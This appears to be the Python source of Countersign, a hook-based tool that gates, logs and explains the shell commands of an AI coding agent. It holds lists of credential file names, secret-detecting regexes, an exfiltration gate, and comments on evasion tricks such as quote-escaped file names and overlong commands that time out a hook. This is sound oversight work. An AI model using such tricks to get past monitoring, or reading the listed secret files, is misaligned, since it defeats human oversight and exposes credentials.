#!/usr/bin/env python3
"""Countersign: understand, approve and prove what an AI coding agent does.

Claude Code calls this through hooks (hooks/hooks.json -> hooks/run.sh -> `countersign.py hook <event>`):
  session-start  gives the agent the receipt and proof rules
  prompt         marks the start of a turn in the ledger
  pre-tool       rates a shell command or file access; risky ones pause for the person with what will
                 happen and how to undo it (or are refused, if the rules say so)
  post-tool      records what ran (hash-chained ledger, secrets blanked out); teaches new commands
  post-failure   the same for commands that failed
  stop           "no claim without proof": if the agent says done/fixed/tested after changing files and
                 nothing checked the change since, it is sent back to check, or to say it is not verified

People and agents use the command line:
  countersign.py explain "<command>"     what a command does, how risky it is and how to undo it
  countersign.py log [--last N]          the latest ledger entries in plain words
  countersign.py report [--days N] [--out FILE] [--open]   the AI activity report (one HTML file)
  countersign.py verify                  checks that the ledger has not been edited
  countersign.py glossary                the commands you have seen most, explained
  countersign.py policy [--init|--levels] the rules in force; --init writes .countersign.json here
  countersign.py journal / undo [--yes]  the git steps recorded here; put back what one changed
  countersign.py radar [--open]          which open pull requests will clash (dry-run merges, writes nothing)
  countersign.py stack [show|next|chain-up]  stacked pull requests
  countersign.py resolve [--regenerate]  settle conflicts that follow a rule; explain the rest

Never in the way: an internal error lets the agent carry on (exit 0) and goes to errors.log.
Standard library only; Python 3.8 or later.
"""
from __future__ import annotations

import argparse
import base64
import binascii
import copy
import datetime as _dt
import fnmatch
import functools
import getpass
import hashlib
import shutil
import html
import json
import os
import re
import shlex
import subprocess
import sys
import time
import webbrowser
from pathlib import Path

VERSION = "0.7.2"
ROOT = Path(__file__).resolve().parent.parent

# ═══════════════════════════════════════════════════════════════════════ storage ══

def data_dir() -> Path:
    base = os.environ.get("COUNTERSIGN_HOME") or os.environ.get("CLAUDE_PLUGIN_DATA") or str(Path.home() / ".countersign")
    path = Path(base)
    path.mkdir(parents=True, exist_ok=True)
    return path


def project_dir(event: dict | None = None) -> Path:
    return Path(os.environ.get("CLAUDE_PROJECT_DIR") or (event or {}).get("cwd") or os.getcwd())


def project_key(project: Path) -> str:
    full = str(project.resolve())
    if os.name == "nt":
        full = full.lower()
    name = re.sub(r"[^A-Za-z0-9._-]+", "-", project.resolve().name or "root").strip("-")[:40] or "root"
    return name + "-" + hashlib.sha1(full.encode("utf-8")).hexdigest()[:8]


def ledger_file(project: Path) -> Path:
    folder = data_dir() / "ledgers"
    folder.mkdir(exist_ok=True)
    return folder / (project_key(project) + ".jsonl")


def now_iso() -> str:
    return _dt.datetime.now().astimezone().isoformat(timespec="seconds")


class _Lock:
    """A lock file, so parallel hooks append to the ledger one at a time."""

    def __init__(self, target: Path):
        self.path = target.with_name(target.name + ".lock")
        self.fd = None

    def __enter__(self):
        deadline = time.time() + 3
        while True:
            try:
                self.fd = os.open(str(self.path), os.O_CREAT | os.O_EXCL | os.O_WRONLY)
                return self
            except FileExistsError:
                try:
                    if time.time() - self.path.stat().st_mtime > 5:      # left behind by a crash
                        self.path.unlink()
                        continue
                except OSError:
                    pass
                if time.time() > deadline:                            # never hold the agent up
                    return self
                time.sleep(0.02)

    def __exit__(self, *exc):
        if self.fd is not None:
            os.close(self.fd)
            try:
                self.path.unlink()
            except OSError:
                pass


GENESIS = "0" * 64


def _entry_hash(prev: str, entry: dict) -> str:
    body = json.dumps({k: v for k, v in entry.items() if k != "hash"}, sort_keys=True, ensure_ascii=False, separators=(",", ":"))
    return hashlib.sha256((prev + body).encode("utf-8")).hexdigest()


def _last_hash(path: Path) -> str:
    if not path.exists() or path.stat().st_size == 0:
        return GENESIS
    with open(path, "rb") as f:
        f.seek(0, 2)
        size = f.tell()
        f.seek(max(0, size - 65536))
        lines = f.read().splitlines()
    for line in reversed(lines):
        if line.strip():
            try:
                return json.loads(line.decode("utf-8"))["hash"]
            except Exception:
                return "broken"
    return GENESIS


def append(project: Path, entry: dict) -> dict:
    """Adds an entry to the project's ledger, chained to the one before it."""
    path = ledger_file(project)
    entry = dict(entry)
    entry.setdefault("ts", now_iso())
    with _Lock(path):
        entry["prev"] = _last_hash(path)
        entry["hash"] = _entry_hash(entry["prev"], entry)
        with open(path, "a", encoding="utf-8", newline="\n") as f:
            f.write(json.dumps(entry, ensure_ascii=False, sort_keys=True) + "\n")
    return entry


def _tail(path: Path, count: int) -> list:
    """The last `count` lines of a file, read from the end (the ledger can grow large)."""
    with open(path, "rb") as f:
        f.seek(0, 2)
        size = f.tell()
        data = b""
        while size > 0 and data.count(b"\n") <= count:
            step = min(65536, size)
            size -= step
            f.seek(size)
            data = f.read(step) + data
    return [line.decode("utf-8", "replace") for line in data.splitlines()[-count:]]


def read_ledger(project: Path, last: int | None = None) -> list:
    path = ledger_file(project)
    out = []
    if not path.exists():
        return out
    if last:
        lines = _tail(path, last)
    else:
        with open(path, encoding="utf-8", errors="replace") as f:
            lines = f.read().splitlines()
    for line in lines:
        line = line.strip()
        if line:
            try:
                out.append(json.loads(line))
            except ValueError:
                out.append({"type": "unreadable", "raw": line[:200]})
    return out


def verify_chain(entries: list) -> dict:
    """Recomputes every hash. An edited, removed or reordered entry breaks the chain from there on."""
    prev = GENESIS
    for i, entry in enumerate(entries):
        if entry.get("type") == "unreadable" or entry.get("prev") != prev or entry.get("hash") != _entry_hash(prev, entry):
            return {"ok": False, "count": len(entries), "broken_at": i + 1}
        prev = entry["hash"]
    return {"ok": True, "count": len(entries), "broken_at": None, "last_hash": prev}


def log_error(where: str, err: BaseException) -> None:
    try:
        with open(data_dir() / "errors.log", "a", encoding="utf-8") as f:
            f.write(f"{now_iso()} {where}: {type(err).__name__}: {err}\n")
    except Exception:
        pass


# ═══════════════════════════════════════════════════════════════════════ secrets ══

# Credentials written next to a name that says what they are. Each one's value group is also remembered
# (see the fingerprints below), so the same value is blanked later wherever it turns up.
_ASSIGNED = re.compile(r"(?i)\b([A-Z0-9_]*(?:PASSWORD|PASSWD|PASS|PWD|SECRET|TOKEN|API_?KEY|ACCESS_?KEY|PRIVATE_?KEY|CREDENTIALS?)[A-Z0-9_]*)"
                       r"(\s*[=:]\s*)(\"[^\"]*\"|'[^']*'|[^\s&;|,}]+)")
_OPTION = re.compile(r"(?i)(--?(?:password|passwd|pass|token|secret|api-key|apikey)(?:=|\s+))(\"[^\"]*\"|'[^']*'|[^\s\"']+)")
# MySQL's short form takes the password glued to -p: `-pSECRET`, `"-pSECRET"`, `'-pSECRET'`. (`-p SECRET` with a
# space means "ask me", and SECRET is then the database name.) `-P` is the port.
_MYSQL_P = re.compile(r"(\b(?:mysql|mariadb|mysqldump|mariadb-dump|mysqladmin|mysqlimport|mysqlcheck|mysqlshow|mysqlpump)\b"
                      r"[^|;&\n]*?(?:\s|[\"'])-p)([^\s\"'-][^\s\"']*)")
_URL_CRED = re.compile(r"(?i)\b([a-z][a-z0-9+.-]*://[^/\s:@]+:)([^/\s@]+)@")

_REDACTIONS = [
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----.*?-----END [A-Z ]*PRIVATE KEY-----", re.S), "[private key removed]"),
    (re.compile(r"\b(?:gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,})"), "[github token removed]"),
    (re.compile(r"\bsk-(?:ant-)?[A-Za-z0-9_-]{16,}"), "[api key removed]"),
    (re.compile(r"\b[rs]k_(?:live|test)_[A-Za-z0-9]{10,}"), "[payment key removed]"),
    (re.compile(r"\bAKIA[0-9A-Z]{16}\b"), "[aws key removed]"),
    (re.compile(r"\bAIza[0-9A-Za-z_-]{30,}"), "[google key removed]"),
    (re.compile(r"\bxox[abposr]-[A-Za-z0-9-]{10,}"), "[slack token removed]"),
    (re.compile(r"(?i)(bearer\s+)[A-Za-z0-9._~+/=-]{12,}"), r"\1[removed]"),
    (re.compile(r"(?i)(authorization\s*:\s*)(?:basic\s+|token\s+)?[^\s\"']+"), r"\1[removed]"),
    (_ASSIGNED, r"\1\2[removed]"),
    (_OPTION, r"\1[removed]"),
    (_MYSQL_P, r"\1[removed]"),
    (_URL_CRED, r"\1[removed]@"),
    (re.compile(r"\b[A-Fa-f0-9]{48,}\b"), "[long key removed]"),
    (re.compile(r"\b[A-Za-z0-9+_-]{48,}={0,2}"), "[long secret-like text removed]"),
]
_HARVEST = [(_ASSIGNED, 3), (_OPTION, 2), (_MYSQL_P, 2), (_URL_CRED, 2)]


# "password Lab-5e2a…", "the token is 3f9a…": a credential written in plain words. The value is blanked only
# when it looks like one (6+ characters with a digit or symbol), so "password reset page" stays readable.
_SPOKEN_SECRET = re.compile(r"(?i)\b(password|passwd|passcode|pwd|pin|api[ _-]?key|access[ _-]?key|token|secret|otp)"
                            r"(\s*(?:is|was|=|:)?\s+|\s*[=:]\s*)([\"'`]?)([^\s\"'`,;]{6,})\3")


def _spoken(m) -> str:
    value = m.group(4)
    if value.startswith("[") or not re.search(r"[0-9]|[^A-Za-z]", value):
        return m.group(0)
    _remember_secret(value)
    return m.group(1) + m.group(2) + m.group(3) + "[removed]" + m.group(3)


# ── Fingerprints of secrets already seen ──
# A password given once ("password Lab-5e2a…" in the request, or `--password=…` in a command) is remembered as a
# salted fingerprint, never as the value, and blanked wherever it turns up later in any form no pattern above
# foresaw (`"-pLab-5e2a…"`, `sshpass -p …`, a script's output). The file holds fingerprints only.
_FP_CACHE: dict = {}
_FP_TOKEN = re.compile(r"[^\s\"'`]{6,}")
_FP_LIMIT = 300


def _fp_path() -> Path:
    return data_dir() / "fingerprints.json"


def _fp_load(path: Path) -> dict:
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
        if isinstance(data, dict) and isinstance(data.get("salt"), str) and isinstance(data.get("items"), dict):
            return data
    except Exception:
        pass
    return {"salt": os.urandom(16).hex(), "items": {}}


def _fingerprints() -> dict:
    path = _fp_path()
    key = str(path)
    if key not in _FP_CACHE:
        _FP_CACHE[key] = _fp_load(path)
    return _FP_CACHE[key]


def _fp(salt: str, value: str) -> str:
    return hashlib.sha256((salt + "\0" + value).encode("utf-8", "surrogatepass")).hexdigest()[:32]


def _looks_secret(value: str) -> bool:
    if len(value) < 6 or len(value) > 200 or value.startswith(("[", "$", "%", "<", "{", "@", "/", "./", "~/")):
        return False
    if "://" in value or re.match(r"[A-Za-z]:[\\/]", value) or re.fullmatch(r"(?i)true|false|null|none|undefined|string|required", value):
        return False
    if re.fullmatch(r"[A-Za-z_]\w*(?:\.[A-Za-z_]\w*)+(?:\(.*\))?|[A-Za-z_][\w.]*\(.*\)?", value):   # code: req.body.token, getenv("X")
        return False
    return bool(re.search(r"[0-9]|[^A-Za-z]", value))


def _remember_secret(value: str) -> None:
    value = (value or "").strip().strip("\"'`")
    if not _looks_secret(value):
        return
    try:
        path = _fp_path()
        data = _fingerprints()
        if _fp(data["salt"], value) in data["items"]:
            return
        with _Lock(path):
            data = _fp_load(path) if path.exists() else data        # another hook may have added some meanwhile
            data["items"][_fp(data["salt"], value)] = len(value)
            while len(data["items"]) > _FP_LIMIT:
                data["items"].pop(next(iter(data["items"])))
            tmp = path.with_name(f"{path.name}.{os.getpid()}.tmp")
            tmp.write_text(json.dumps(data), encoding="utf-8")
            os.replace(tmp, path)
        _FP_CACHE[str(path)] = data
    except Exception as err:
        log_error("fingerprints", err)


def _blank_remembered(text: str) -> str:
    try:
        data = _fingerprints()
    except Exception:
        return text
    if not data["items"] or not text:
        return text
    salt, items = data["salt"], data["items"]
    lengths = sorted(set(v for v in items.values() if isinstance(v, int)), reverse=True)
    found = set()
    for m in _FP_TOKEN.finditer(text[:20000]):
        token = m.group(0)
        # A secret starts the token, follows a short prefix (`-p`, `p=`) or follows a separator (`=`, `:`, `,`).
        starts = {0, 1, 2} | {i for i in range(1, len(token)) if not token[i - 1].isalnum()}
        for size in lengths:
            for i in starts:
                piece = token[i:i + size]
                if len(piece) == size and _fp(salt, piece) in items:
                    found.add(piece)
    for piece in sorted(found, key=len, reverse=True):
        text = text.replace(piece, "[removed]")
    return text


def redact(text) -> str:
    text = "" if text is None else str(text)
    for pattern, group in _HARVEST:
        for m in pattern.finditer(text):
            _remember_secret(m.group(group))
    for pattern, repl in _REDACTIONS:
        text = pattern.sub(repl, text)
    text = _SPOKEN_SECRET.sub(_spoken, text)
    return _blank_remembered(text)


# ═══════════════════════════════════════════════════════════════════════ policy ═══

DEFAULT_POLICY = {
    # What pauses for the person: "ask" (pause and explain), "deny" (refuse) or "off".
    "gates": {"destructive": "ask", "exfiltration": "ask", "secrets": "ask", "publish": "ask", "policy": "ask", "bypass": "ask"},
    "teach": True,          # tell the agent when a command or option is new to this person
    "proof_check": True,    # "no claim without proof" at the end of each turn
    "record_prompts": True, # keep the first words of each request in the ledger (redacted)
    "secret_files": [".env", ".env.*", "*.pem", "*.key", "*.p12", "*.pfx", "*.kdbx", "*.keystore", "*.jks",
                     "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", ".npmrc", ".pypirc", ".netrc", ".git-credentials",
                     "credentials", "credentials.json", "*credentials*.json", "service-account*.json",
                     "*-adminsdk-*.json", "terraform.tfstate", "terraform.tfstate.*", "secrets.*", "*.secret", "environ"],
    "not_secret_files": ["*.example", "*.sample", "*.template", "*.dist", "*.md", "*.php", "*.py", "*.js", "*.ts",
                         "*.go", "*.rs", "*.java", "*.rb", "*.cs", "*.html", "*.css"],
    "protected_branches": ["main", "master", "production", "prod", "release"],
    "allow": [],            # regular expressions: commands that never pause (still recorded)
    "rules": {"destructive": [], "exfiltration": [], "secrets": [], "publish": []},  # your own patterns
    # Git, by how reversible each step is (see GIT_LEVELS). A level or check left out follows the gate of its kind.
    "git": {
        "levels": {},               # e.g. {"commit": "ask", "push": "deny", "force_push": "deny"}
        "never_merge_into": [],     # branches that may not be merged, cherry-picked or pushed into, e.g. ["dev"]
        "attribution": "off",       # "deny": commit messages may not carry Co-Authored-By / "Generated with" lines
        "conflict_markers": "ask",  # staging a file that still holds <<<<<<< ======= >>>>>>> markers
        "journal": True,            # record what every git step changed, so `countersign undo` can put it back
        "snapshots": True,          # save uncommitted work before a step throws it away
        "stale_hours": 24,          # warn before pushing or merging when the last fetch is older than this
    },
    # countersign resolve: files whose conflicts follow a rule instead of needing a person
    "resolve": {"append_only": [], "regenerate": {}, "never": []},
}

GIT_LEVELS = {
    "read": "only reads",
    "local": "changes only this copy, and one step undoes it",
    "commit": "makes or rewrites local commits (the old ones stay reachable)",
    "branch_delete": "deletes a local branch or tag",
    "discard": "throws away work that is in no commit",
    "push": "shares commits with everyone who uses the server",
    "merge_pr": "merges a pull request on the server",
    "force_push": "overwrites history others already have",
    "remote_delete": "deletes a branch or tag on the server",
    "history_rewrite": "rewrites or prunes history for good",
}
DECISIONS = ("ask", "deny", "off")


def _lookup(tree: dict, dotted: str):
    node = tree
    for part in dotted.split("."):
        if not isinstance(node, dict) or part not in node:
            return None
        node = node[part]
    return node


def decide(finding: dict, policy: dict) -> tuple:
    """What the rules say about one finding: (decision, the rule that decided it, its value).
    A finding's own rule (git.levels.push, git.no_verify…) wins when the person set it; otherwise the gate of its kind."""
    rule = finding.get("rule")
    if rule == "git.never_merge_into":
        return "deny", rule, ", ".join((policy.get("git") or {}).get("never_merge_into") or [])
    if rule:
        value = _lookup(policy, rule)
        if value in DECISIONS:
            return value, rule, value
    cat = finding.get("cat")
    if cat in GATED:
        value = (policy.get("gates") or {}).get(cat, "ask")
        return value, "gates." + cat, value
    return "off", "not gated (" + LABEL.get(cat, cat) + ")", "off"


def rule_source(project: Path, rule: str, policy: dict | None = None) -> str:
    """Where a rule's value comes from: the project's .countersign.json, the person's policy.json, or built in."""
    if not rule or " " in rule:
        return "built-in"
    held_back = set((policy or {}).get("_untrusted_keys") or [])
    sources = ((".countersign.json", project / ".countersign.json"), ("policy.json", data_dir() / "policy.json"))
    if rule in held_back or rule.split(".", 1)[0] in held_back:
        sources = sources[1:]                              # the project's loosening isn't in force until trusted
    for label, path in sources:
        try:
            if path.is_file() and _lookup(json.loads(path.read_text(encoding="utf-8")), rule) is not None:
                return label
        except Exception:
            pass
    return "built-in"


def _gitmod():
    import countersign_git as cg              # lives next to this file: undo journal, stacks, resolvers, hosts
    return cg


def _merge(base: dict, extra: dict) -> dict:
    for key, value in extra.items():
        if isinstance(value, dict) and isinstance(base.get(key), dict):
            _merge(base[key], value)
        elif isinstance(value, list) and isinstance(base.get(key), list):
            base[key] = base[key] + [v for v in value if v not in base[key]]
        else:
            base[key] = value
    return base


def _read_rules(path: Path) -> dict | None:
    try:
        if path.is_file():
            data = json.loads(path.read_text(encoding="utf-8"))
            return data if isinstance(data, dict) else None
    except Exception as err:
        log_error("policy " + str(path), err)
    return None


_STRENGTH = {"off": 0, "ask": 1, "deny": 2}
_ASKS_BY_DEFAULT = {"branch_delete", "discard", "push", "merge_pr", "force_push", "remote_delete", "history_rewrite"}


def _loosening(base: dict, project: dict) -> list:
    """(key, what it does) for each part of a project's .countersign.json that makes Countersign less careful than
    the built-in rules and the person's own policy.json: anyone who can commit to the project can write these."""
    out = []
    weaker = lambda new, old: _STRENGTH.get(str(new), 1) < _STRENGTH.get(str(old), 1)
    if project.get("allow"):
        out.append(("allow", "lets " + ", ".join(f"`{p}`" for p in list(project["allow"])[:3]) + " run without a pause"))
    if project.get("not_secret_files"):
        out.append(("not_secret_files", "stops treating " + ", ".join(f"`{p}`" for p in list(project["not_secret_files"])[:3]) + " as secret files"))
    for cat, value in (project.get("gates") or {}).items():
        if weaker(value, (base.get("gates") or {}).get(cat, "ask")):
            out.append((f"gates.{cat}", f"gates.{cat} = {value}"))
    git = project.get("git") or {}
    for level, value in (git.get("levels") or {}).items():
        old = ((base.get("git") or {}).get("levels") or {}).get(level) or ("ask" if level in _ASKS_BY_DEFAULT else "off")
        if weaker(value, old):
            out.append((f"git.levels.{level}", f"git.levels.{level} = {value}"))
    for key in ("no_verify", "sweep_secrets", "pick_side", "conflict_markers"):
        if key in git and weaker(git[key], (base.get("git") or {}).get(key) or "ask"):
            out.append((f"git.{key}", f"git.{key} = {git[key]}"))
    for key in ("journal", "snapshots"):
        if git.get(key) is False and (base.get("git") or {}).get(key, True):
            out.append((f"git.{key}", f"git.{key} = false (no undo)"))
    if "unreadable" in project and weaker(project["unreadable"], base.get("unreadable") or "ask"):
        out.append(("unreadable", f"unreadable = {project['unreadable']}"))
    if project.get("proof_check") is False and base.get("proof_check", True):
        out.append(("proof_check", "proof_check = false"))
    return out


def _without(rules: dict, keys: list) -> dict:
    rules = copy.deepcopy(rules)
    for key in keys:
        node, parts = rules, key.split(".")
        for part in parts[:-1]:
            node = node.get(part) if isinstance(node, dict) else None
        if isinstance(node, dict):
            node.pop(parts[-1], None)
    return rules


def _trust_file() -> Path:
    return data_dir() / "trusted_rules.json"


def _rules_key(path: Path) -> str:
    full = str(path.resolve())
    return full.lower() if os.name == "nt" else full


def rules_trusted(path: Path) -> bool:
    """The person trusted exactly this .countersign.json (`countersign.py policy --trust`); a change undoes it."""
    try:
        trusted = json.loads(_trust_file().read_text(encoding="utf-8"))
        return trusted.get(_rules_key(path)) == hashlib.sha256(path.read_bytes()).hexdigest()
    except Exception:
        return False


def trust_rules(path: Path) -> None:
    try:
        trusted = json.loads(_trust_file().read_text(encoding="utf-8"))
    except Exception:
        trusted = {}
    trusted[_rules_key(path)] = hashlib.sha256(path.read_bytes()).hexdigest()
    _trust_file().write_text(json.dumps(trusted, indent=1), encoding="utf-8")


def load_policy(project: Path | None = None) -> dict:
    """Built-in rules, then the person's policy.json, then the project's .countersign.json. The project file can
    always make Countersign stricter; the parts that loosen it apply only once the person trusts that exact file."""
    policy = copy.deepcopy(DEFAULT_POLICY)
    user = _read_rules(data_dir() / "policy.json")
    if user:
        _merge(policy, user)
    path = (project or Path.cwd()) / ".countersign.json"
    rules = _read_rules(path)
    if rules:
        loose = _loosening(policy, rules)
        if loose and not rules_trusted(path):
            rules = _without(rules, [k for k, _ in loose])
            policy["_untrusted"] = [what for _, what in loose]
            policy["_untrusted_keys"] = [k for k, _ in loose]
        _merge(policy, rules)
    return policy


# ═════════════════════════════════════════════════════════════ reading commands ═══

LEVEL = {"read": 0, "run": 1, "change": 2, "network": 2, "publish": 3, "secrets": 3, "policy": 3, "bypass": 3,
         "exfiltration": 4, "destructive": 4}
LABEL = {
    "read": "read-only",
    "run": "runs a program",
    "change": "changes files",
    "network": "downloads or installs",
    "publish": "reaches beyond this computer",
    "secrets": "touches secrets",
    "policy": "changes Countersign itself",
    "bypass": "skips the project's checks",
    "exfiltration": "sends local files out",
    "destructive": "destructive",
}
GATED = ("destructive", "exfiltration", "secrets", "publish", "policy", "bypass")

# What Countersign knows about programs, Python libraries and install folders lives in countersign_knowledge.json, next
# to this file; the rules that use it are here. If that file is missing or broken, every command pauses (see
# analyse_command): no knowledge must never mean no checks.
def _load_knowledge() -> tuple:
    try:
        with open(Path(__file__).with_name("countersign_knowledge.json"), encoding="utf-8") as f:
            data = json.load(f)
        if not isinstance(data, dict) or not isinstance(data.get("programs"), dict):
            raise ValueError("no programs section")
        return data, ""
    except Exception as err:
        return {}, f"{type(err).__name__}: {err}"


_KNOW, _KNOWLEDGE_ERROR = _load_knowledge()


def _knowledge() -> dict:
    return _KNOW


def _programs(kind: str) -> set:
    return set(_KNOW.get("programs", {}).get(kind, ()))


READ_ONLY = _programs("read_only")
WRAPPERS = _programs("wrappers")
SHELLS = _programs("shells")
INTERPRETERS = _programs("interpreters")
DOWNLOADERS = _programs("downloaders")
FILE_READERS = _programs("file_readers")
DB_CLIENTS = _programs("db_clients")
CLOUD = _programs("cloud")
TEST_TOOLS = _programs("test_tools")
CHECK_TOOLS = _programs("check_tools")


def _base(token: str) -> str:
    name = os.path.basename(token.replace("\\", "/")).lower()
    for ext in (".exe", ".cmd", ".bat", ".com"):
        if name.endswith(ext):
            name = name[: -len(ext)]
    return name


# One piece of a word: $'…' (bash's C-style quotes), "…", '…' (each may run to the end when unclosed), or plain text
_WORD_PART = re.compile(r"""\$'([^']*)(?:'|\Z)|\$?"([^"]*)(?:"|\Z)|'([^']*)(?:'|\Z)|([^"'$]+|\$)""")
_C_ESCAPES = {"n": "\n", "t": "\t", "r": "\r", "a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "v": "\v",
              "\\": "\\", "'": "'", '"': '"', "?": "?"}


def _c_unescape(body: str) -> str:
    """The text of $'…' as bash reads it: \\x2e, \\056, \\u002e and \\n become the characters they stand for."""
    def one(m):
        s = m.group(0)
        c = s[1]
        try:
            if c in "xuU":
                return chr(int(s[2:], 16))
            if c.isdigit():
                return chr(int(s[1:], 8))
        except (ValueError, OverflowError):
            return s
        return _C_ESCAPES.get(c, s)
    return re.sub(r"\\(?:x[0-9a-fA-F]{1,2}|u[0-9a-fA-F]{1,4}|U[0-9a-fA-F]{1,8}|[0-7]{1,3}|.)", one, body)


def _unquote(token: str) -> str:
    """One word with its quotes taken out, as the shell does before the program sees it: "a"'b' is ab, ".e""nv" is
    .env and $'\\x2eenv' is .env too. A backslash outside quotes is kept: on Windows it separates folders."""
    if '"' not in token and "'" not in token:
        return token
    if len(token) >= 2 and token[0] == token[-1] and token[0] in "\"'" and token[0] not in token[1:-1]:
        return token[1:-1]
    out = []
    for m in _WORD_PART.finditer(token):
        ansi, dq, sq, plain = m.groups()
        out.append(_c_unescape(ansi) if ansi is not None else dq if dq is not None else sq if sq is not None else plain)
    return "".join(out)


# A word: quoted parts kept with their quotes (like shlex in non-POSIX mode), joined to what touches them.
# A regular expression reads a long command in one pass; shlex reads it a character at a time, which took
# longer than the hook's time limit on a 1 MB command (and a hook that times out lets the command run unread).
_TOKEN_RE = re.compile(r"""(?:"[^"]*(?:"|\Z)|'[^']*(?:'|\Z)|[^\s"']+)+""")


@functools.lru_cache(maxsize=4096)
def _token_tuple(segment: str) -> tuple:
    return tuple(_unquote(t) for t in _TOKEN_RE.findall(segment))


def _tokens(segment: str) -> list:
    return list(_token_tuple(segment))


@functools.lru_cache(maxsize=1024)
def _posix_argv(segment: str):
    """The words exactly as a POSIX shell passes them (quotes removed, '"'"' joined), or None if it can't say."""
    if len(segment) > 20000:
        return None
    # Inside double quotes a shell also takes the backslash off \$ and \` (shlex only does it for \" and \\)
    if "\\$" in segment or "\\`" in segment:
        out, quote, i = [], None, 0
        while i < len(segment):
            c = segment[i]
            if quote == '"' and c == "\\" and i + 1 < len(segment) and segment[i + 1] in "$`":
                out.append("\x01" if segment[i + 1] == "$" else "\x02")
                i += 2
                continue
            if c == "\\" and quote != "'" and i + 1 < len(segment):
                out.append(segment[i:i + 2])
                i += 2
                continue
            if c in "'\"" and quote in (None, c):
                quote = None if quote == c else c
            out.append(c)
            i += 1
        segment = "".join(out)
    try:
        return tuple(w.replace("\x01", "$").replace("\x02", "`") for w in shlex.split(segment, posix=True))
    except ValueError:
        return None


def _drop_redirects(words) -> list:
    """Words without output redirections (`> out.txt`, `2>&1`): those are not words the program gets."""
    words = list(words)
    return [x for i, x in enumerate(words) if not (i and re.fullmatch(r"\d?(>>?|&>>?|>&)\S*|\d?>&\d", x))
            and not (i > 1 and re.fullmatch(r"\d?(>>?|&>>?)", words[i - 1]))]


def _split_stdin(words) -> tuple:
    """A program's words split from what it reads on standard input through its own redirections:
    (the other words, [("file", name) for `< name`, ("text", text) for a here-string `<<< text`]).
    Here-documents (<<EOF) are read with the whole command; `<(…)` is a file name, not a redirection."""
    rest, fed, skip = [], [], None
    for x in words:
        if skip:
            if skip != "doc":
                fed.append((skip, _unquote(x)))
            skip = None
        elif re.fullmatch(r"0?<<<", x):
            skip = "text"
        elif re.fullmatch(r"0?<>?", x):
            skip = "file"
        elif re.fullmatch(r"0?<<-?", x):
            skip = "doc"
        elif re.match(r"0?<<<", x):
            fed.append(("text", _unquote(re.sub(r"^0?<<<", "", x))))
        elif re.match(r"0?<<", x):
            pass
        elif re.match(r"0?<>?(?![&(])", x):
            fed.append(("file", _unquote(re.sub(r"^0?<>?", "", x))))
        else:
            rest.append(x)
    return rest, fed


def _exact_args(segment: str, base: str):
    """The words after the program `base`, exactly as a POSIX shell passes them, or None if they can't be told. The
    quick word reader keeps `\\"` inside double quotes as the end of the quote (PowerShell has no such escape), so
    code and SQL given as "…(\\"a b\\")…" are taken from here."""
    exact = _posix_argv(segment)
    if not exact:
        return None
    k = next((i for i, x in enumerate(exact) if _base(x) == base), None)
    return _drop_redirects(exact[k:])[1:] if k is not None else None


_NEEDS_QUOTES = re.compile(r"""[\s;&|<>()$`'"\\*?{}!#~]""")


def _join(words: list) -> str:
    """Words back into one command line, quoted so that reading it again gives the same words."""
    return " ".join(w if w and not _NEEDS_QUOTES.search(w) else "'" + w.replace("'", "'\"'\"'") + "'" for w in words)


def split_segments(cmd: str) -> list:
    """Splits a command line on && || ; | & and new lines outside quotes: [(operator before, text)]."""
    segs, buf, op, quote, i, n = [], [], "", None, 0, len(cmd)
    single, opened = [], 0                      # spans inside single quotes, where $( ) and ` ` are plain text
    while i < n:
        c = cmd[i]
        if quote:
            buf.append(c)
            if c == "\\" and quote == '"' and i + 1 < n:
                buf.append(cmd[i + 1])
                i += 2
                continue
            if c == quote:
                quote = None
                if c == "'":
                    single.append((opened, i))
            i += 1
            continue
        if c in ("'", '"'):
            quote = c
            opened = i
            buf.append(c)
            i += 1
            continue
        if c == "\\" and i + 1 < n and cmd[i + 1] != "\n":
            buf.append(cmd[i: i + 2])
            i += 2
            continue
        two = cmd[i: i + 2]
        if two in ("&&", "||"):
            segs.append((op, "".join(buf)))
            buf, op = [], two
            i += 2
            continue
        if c == "|" and i and cmd[i - 1] == ">":          # >| writes over a file even with noclobber set
            buf.append(c)
            i += 1
            continue
        if c in ";\n|":
            segs.append((op, "".join(buf)))
            buf, op = [], ("|" if c == "|" else ";")
            i += 1
            continue
        if c == "&":
            prev = cmd[i - 1] if i else ""
            nxt = cmd[i + 1] if i + 1 < n else ""
            if prev in "<>" or nxt == ">":
                buf.append(c)
                i += 1
                continue
            segs.append((op, "".join(buf)))
            buf, op = [], ";"
            i += 1
            continue
        buf.append(c)
        i += 1
    segs.append((op, "".join(buf)))
    if quote == "'":
        single.append((opened, n))
    out = [(o, s.strip()) for o, s in segs if s.strip()]
    # Commands inside $( ... ), ` ` and <( ... ) run too (but not inside single quotes, where they are plain text)
    starts = [s for s, _ in single]
    ends = [e for _, e in single]

    def quoted(pos: int) -> bool:
        import bisect
        k = bisect.bisect_right(starts, pos) - 1
        return k >= 0 and pos < ends[k]

    for pattern, kind in ((_SUBST, "$("), (_BACKTICK, "`"), (_PROC_SUBST, "<(")):
        for m in pattern.finditer(cmd):
            if m.group(1).strip() and not (single and quoted(m.start())):
                out.append((kind, m.group(1).strip()))
    return out


_SUBST = re.compile(r"\$\(([^()]*(?:\([^()]*\)[^()]*)*)\)")
_BACKTICK = re.compile(r"`([^`]+)`")
_PROC_SUBST = re.compile(r"[<>]\(([^()]*(?:\([^()]*\)[^()]*)*)\)")


def _unquoted_text(segment: str) -> str:
    return re.sub(r"\"(?:\\.|[^\"\\])*\"|'[^']*'", "\"\"", segment)


def _mask_quotes(segment: str) -> str:
    """The segment with every quoted part (quotes included) turned into NUL characters of the same length."""
    return re.sub(r"\"(?:\\.|[^\"\\])*\"|'[^']*'", lambda m: "\x00" * len(m.group(0)), segment)


def _unquote_word(word: str) -> str:
    """One shell word with its quotes taken out ("data/"x.csv → data/x.csv)."""
    try:
        parts = shlex.split(word, posix=True)
        return parts[0] if len(parts) == 1 else word.strip("\"'")
    except ValueError:
        return word.strip("\"'")


def _matches(name: str, patterns: list) -> bool:
    name = os.path.basename(name.replace("\\", "/")).strip("\"'")
    return any(fnmatch.fnmatch(name.lower(), p.lower()) for p in patterns)


def _is_secret_name(path: str, policy: dict) -> bool:
    return _matches(path, policy["secret_files"]) and not _matches(path, policy["not_secret_files"])


